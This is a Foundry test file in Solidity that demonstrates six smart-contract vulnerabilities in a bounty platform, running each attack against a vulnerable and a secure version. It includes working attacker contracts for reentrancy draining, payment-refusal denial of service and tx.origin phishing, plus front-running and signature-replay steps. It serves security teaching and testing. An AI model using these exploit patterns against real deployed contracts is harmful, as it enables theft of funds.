// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

import {BountyRegistry as VulnRegistry} from "../../src/vulnerable/BountyRegistry.sol";
import {BountyPayout as VulnPayout} from "../../src/vulnerable/BountyPayout.sol";
import {BountySubmissions as VulnSubmissions} from "../../src/vulnerable/BountySubmissions.sol";
import {BountyBatchPayout as VulnBatch} from "../../src/vulnerable/BountyBatchPayout.sol";
import {BountyClaim as VulnClaim} from "../../src/vulnerable/BountyClaim.sol";
import {BountyVoucherPayout as VulnVoucher} from "../../src/vulnerable/BountyVoucherPayout.sol";

import {BountyRegistry as SecRegistry} from "../../src/secure/BountyRegistry.sol";
import {BountyPayout as SecPayout} from "../../src/secure/BountyPayout.sol";
import {BountySubmissions as SecSubmissions} from "../../src/secure/BountySubmissions.sol";
import {BountyBatchPayout as SecBatch} from "../../src/secure/BountyBatchPayout.sol";
import {BountyClaim as SecClaim} from "../../src/secure/BountyClaim.sol";
import {BountyVoucherPayout as SecVoucher} from "../../src/secure/BountyVoucherPayout.sol";

interface ITWithdraw {
    function withdrawReward() external;
}

interface ITApprove {
    function approveReport(uint256 id) external;
}

// Attaquant : reentrancy
contract TAttacker {
    ITWithdraw public immutable payout;

    constructor(address _payout) {
        payout = ITWithdraw(_payout);
    }

    function attack() external {
        payout.withdrawReward();
    }

    receive() external payable {
        if (address(payout).balance >= 1 ether) {
            payout.withdrawReward();
        }
    }
}

// Attaquant : refuse les ETH (DoS)
contract TReverter {
    receive() external payable {
        revert("I refuse your ETH");
    }
}

// Contrat piege : phishing tx.origin
contract TPhishing {
    ITApprove public immutable target;
    uint256 public immutable reportId;

    constructor(address _target, uint256 _reportId) {
        target = ITApprove(_target);
        reportId = _reportId;
    }

    function claimGift() external {
        target.approveReport(reportId);
    }
}

contract EtherShieldDemoTest is Test {
    uint256 companyKey = 0xA11CE; // cle de TEST sans valeur
    address company;
    address admin = makeAddr("admin");
    address hunter = makeAddr("hunter");
    address attacker = makeAddr("attacker");

    function setUp() public {
        company = vm.addr(companyKey);
        vm.deal(company, 100 ether);
    }

    // ---------- 1. Access Control ----------

    function test_1_accessControl() public {
        // VULNERABLE
        VulnRegistry v = new VulnRegistry();
        vm.prank(company);
        v.createProgram{value: 5 ether}();

        vm.prank(attacker);
        v.closeProgram(1);
        vm.prank(attacker);
        v.setReward(1, 0);

        (, uint256 reward, bool active) = v.programs(1);
        assertFalse(active);
        assertEq(reward, 0);
        console.log("[1][VULNERABLE] programme ferme + recompense a 0 par l'attaquant");

        // SECURE
        SecRegistry s = new SecRegistry();
        vm.prank(company);
        s.createProgram{value: 5 ether}();

        vm.prank(attacker);
        vm.expectRevert(SecRegistry.NotOwner.selector);
        s.closeProgram(1);

        vm.prank(attacker);
        vm.expectRevert(SecRegistry.NotOwner.selector);
        s.setReward(1, 0);

        (, uint256 rewardS, bool activeS) = s.programs(1);
        assertTrue(activeS);
        assertEq(rewardS, 5 ether);
        console.log("[1][SECURE]     attaque bloquee (NotOwner)");
    }

    // ---------- 2. Reentrancy ----------

    function test_2_reentrancy() public {
        // VULNERABLE
        VulnPayout vp = new VulnPayout();
        TAttacker atkV = new TAttacker(address(vp));

        vm.startPrank(company);
        vp.depositReward{value: 5 ether}(hunter);
        vp.depositReward{value: 1 ether}(address(atkV));
        vm.stopPrank();

        console.log("[2] Contrat avant attaque (ETH) :", address(vp).balance / 1 ether);
        atkV.attack();
        console.log("[2] Contrat apres attaque (ETH) :", address(vp).balance / 1 ether);
        console.log("[2] Attaquant a vole (ETH)      :", address(atkV).balance / 1 ether);

        assertEq(address(vp).balance, 0);
        assertEq(address(atkV).balance, 6 ether);
        console.log("[2][VULNERABLE] contrat vide : 6 ETH voles pour 1 ETH du");

        // SECURE
        SecPayout sp = new SecPayout();
        TAttacker atkS = new TAttacker(address(sp));

        vm.startPrank(company);
        sp.depositReward{value: 5 ether}(hunter);
        sp.depositReward{value: 1 ether}(address(atkS));
        vm.stopPrank();

        vm.expectRevert();
        atkS.attack();

        assertEq(address(sp).balance, 6 ether);
        assertEq(address(atkS).balance, 0);

        vm.prank(hunter);
        sp.withdrawReward();
        assertEq(hunter.balance, 5 ether);
        console.log("[2][SECURE]     attaque bloquee, hacker honnete paye");
    }

    // ---------- 3. tx.origin ----------

    function test_3_txOrigin() public {
        // VULNERABLE
        vm.prank(admin);
        VulnSubmissions vs = new VulnSubmissions();

        vm.prank(attacker);
        uint256 idV = vs.submitReport(1);
        TPhishing phishV = new TPhishing(address(vs), idV);

        vm.prank(admin, admin); // l'admin signe la transaction : tx.origin = admin
        phishV.claimGift();

        (,, bool approvedV) = vs.reports(idV);
        assertTrue(approvedV);
        console.log("[3][VULNERABLE] faux rapport valide par phishing");

        // SECURE
        vm.prank(admin);
        SecSubmissions ss = new SecSubmissions();

        vm.prank(attacker);
        uint256 idS = ss.submitReport(1);
        TPhishing phishS = new TPhishing(address(ss), idS);

        vm.prank(admin, admin);
        vm.expectRevert("Not admin");
        phishS.claimGift();

        (,, bool approvedS) = ss.reports(idS);
        assertFalse(approvedS);
        console.log("[3][SECURE]     phishing bloque (Not admin)");
    }

    // ---------- 4. Denial of Service ----------

    function test_4_denialOfService() public {
        // VULNERABLE
        VulnBatch vb = new VulnBatch();
        TReverter revV = new TReverter();

        vm.startPrank(company);
        vb.depositReward{value: 1 ether}(hunter);
        vb.depositReward{value: 1 ether}(address(revV));
        vm.stopPrank();

        vm.expectRevert("Payment failed");
        vb.payAll();

        assertEq(address(vb).balance, 2 ether);
        assertEq(vb.rewards(hunter), 1 ether);
        console.log("[4][VULNERABLE] payAll() bloque, 2 ETH geles");

        // SECURE
        SecBatch sb = new SecBatch();
        TReverter revS = new TReverter();

        vm.startPrank(company);
        sb.depositReward{value: 1 ether}(hunter);
        sb.depositReward{value: 1 ether}(address(revS));
        vm.stopPrank();

        vm.prank(address(revS));
        vm.expectRevert("Transfer failed");
        sb.withdrawReward();

        vm.prank(hunter);
        sb.withdrawReward();
        assertEq(hunter.balance, 1 ether);
        assertEq(address(sb).balance, 1 ether);
        console.log("[4][SECURE]     l'attaquant ne bloque que lui-meme");
    }

    // ---------- 5. Front-running ----------

    function test_5_frontRunning() public {
        bytes32 finding = keccak256("SQL injection on /login");

        // VULNERABLE
        VulnClaim vc = new VulnClaim();
        vm.prank(company);
        vc.fund{value: 5 ether}();

        vm.prank(attacker); // copie le hash vu dans le mempool et passe en premier
        vc.claim(finding);

        vm.prank(hunter);
        vm.expectRevert("Already claimed");
        vc.claim(finding);

        assertEq(vc.finderOf(finding), attacker);
        assertEq(attacker.balance, 1 ether);
        console.log("[5][VULNERABLE] l'attaquant a vole la prime");

        // SECURE
        SecClaim sc = new SecClaim();
        vm.prank(company);
        sc.fund{value: 5 ether}();

        bytes32 salt = keccak256("hunter-secret-salt");
        bytes32 commitment = keccak256(abi.encode(finding, salt, hunter));

        vm.prank(hunter);
        sc.commit(commitment);
        vm.roll(block.number + 1);

        vm.prank(attacker);
        vm.expectRevert("No commit");
        sc.reveal(finding, salt);

        vm.prank(hunter);
        sc.reveal(finding, salt);

        assertEq(sc.finderOf(finding), hunter);
        assertEq(hunter.balance, 1 ether);
        console.log("[5][SECURE]     commit-reveal : le hacker honnete est paye");
    }

    // ---------- 6. Signature Replay ----------

    function test_6_signatureReplay() public {
        _replayVulnerable();
        _replaySecure();
    }

    function _replayVulnerable() internal {
        VulnVoucher vv = new VulnVoucher(company);
        vm.prank(company);
        vv.fund{value: 5 ether}();

        bytes32 digest = vv.voucherDigest(hunter, 1 ether);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(companyKey, digest);

        for (uint256 i = 0; i < 5; i++) {
            vv.claim(hunter, 1 ether, v, r, s);
        }

        assertEq(address(vv).balance, 0);
        assertEq(hunter.balance, 5 ether);
        console.log("[6][VULNERABLE] cagnotte videe avec un seul bon signe");
    }

    function _signSecure(SecVoucher sv, uint256 deadline) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        (v, r, s) = vm.sign(companyKey, sv.voucherDigest(hunter, 1 ether, 1, deadline));
    }

    function _replaySecure() internal {
        SecVoucher sv = new SecVoucher(company);
        vm.prank(company);
        sv.fund{value: 5 ether}();

        uint256 deadline = block.timestamp + 1 days;
        (uint8 v, bytes32 r, bytes32 s) = _signSecure(sv, deadline);

        sv.claim(hunter, 1 ether, 1, deadline, v, r, s); // paiement legitime

        vm.expectRevert("Nonce already used");
        sv.claim(hunter, 1 ether, 1, deadline, v, r, s); // rejeu bloque

        assertEq(address(sv).balance, 4 ether);
        console.log("[6][SECURE]     rejeu bloque (nonce)");
    }
}
